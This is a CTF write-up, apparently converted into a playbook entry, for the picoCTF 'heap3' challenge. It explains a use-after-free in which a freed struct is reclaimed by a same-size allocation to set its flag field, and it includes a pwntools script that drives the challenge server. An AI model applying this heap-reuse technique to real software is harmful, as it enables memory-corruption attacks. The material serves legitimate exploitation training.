# heap3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E06A2F540FCFFCE`
> Repository: CUCTF/ctf-writeups
> Original path: picoctf/pwn/heap3/writeup.md
> Source: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/picoctf/pwn/heap3/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Upon execution, the given executable prompts the user for one of 6 choices in a loop: 1. Print the address and value of x->flag where x is a struct defined as follows: 2. Allocate a heap buffer of any desired size and fill it with an arbitrary value 3. Print the value of x->flag 4. Check if the win condition is met, that is, the value of x->flag is the string "pico". If this is the case, the actual CTF flag is read from disk and printed. 5. Free x 6. Exit the program Note that before prompting the user, the program allocates x on the heap using malloc and sets the value of x->flag to "bico". The goal of the challenge is to manipulate the value of x->flag without any direct way of doing so.

## Concept

The main vulnerability is that the win condition can still be checked after x is free'd. If we run option 5 (free) and then option 4 (check win), the program reads unallocated memory. Additionally, by giving us the option to allocate and set our own block on the heap, there is a chance that the memory allocator will place the new block where x used to be, thus giving us control over the value of x->flag.

## Objective

Reproduce the documented solution for heap3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Context
- Exploit

## Tools

python, pwntools

## Phases

### analysis: Context

Upon execution, the given executable prompts the user for one of 6 choices in a loop: 1. Print the address and value of x->flag where x is a struct defined as follows: 2. Allocate a heap buffer of any desired size and fill it with an arbitrary value 3. Print the value of x->flag 4. Check if the win condition is met, that is, the value of x->flag is the string "pico". If this is the case, the actual CTF flag is read from disk and printed. 5. Free x 6. Exit the program Note that before prompting t

```c
typedef struct {
	char a[10];
	char b[10];
	char c[10];
	char flag[5];
} object;

object *x;
```

### exploitation: Exploit

To maximize the chances of a new block being placed where x used to be, we should allocate a block of the same size. Since this struct only contains characters, each taking up one byte, the total size is 3*10+5=35 bytes. The first 30 bytes of the struct do not matter for this challenge, so we can just write A's. The next 4 should be pico followed by the null terminator. Even if matching the size increases the chance, the placement is unlikely to match on the first try. We should therefore repeat

```python
from pwn import *

# chall = process("./chall") # For local testing
chall = remote("tethys.picoctf.net", 57592) # Challenge server

# Select option 5: Free object
chall.sendline(b"5")

# Keep allocating 35 bytes
for i in range(100):
    chall.sendline(b"2") # Select option 2: Allocate on heap
    chall.sendline(b"35") # Size of allocation
    chall.send(b"A" * 30)
    chall.sendline(b"pico\0")

chall.interactive()
```

**Expected:** returns standard I/O to us letting us print the value of x->flag to confirm our data is now present there, before running the victory check and obtaining our flag.

## Source

- Repository: `CUCTF/ctf-writeups`
- Path: `picoctf/pwn/heap3/writeup.md`
- Commit: `735ab9bae56924b6ef14323a8f57b96076d0c19c`
- URL: https://github.com/CUCTF/ctf-writeups/blob/735ab9bae56924b6ef14323a8f57b96076d0c19c/picoctf/pwn/heap3/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
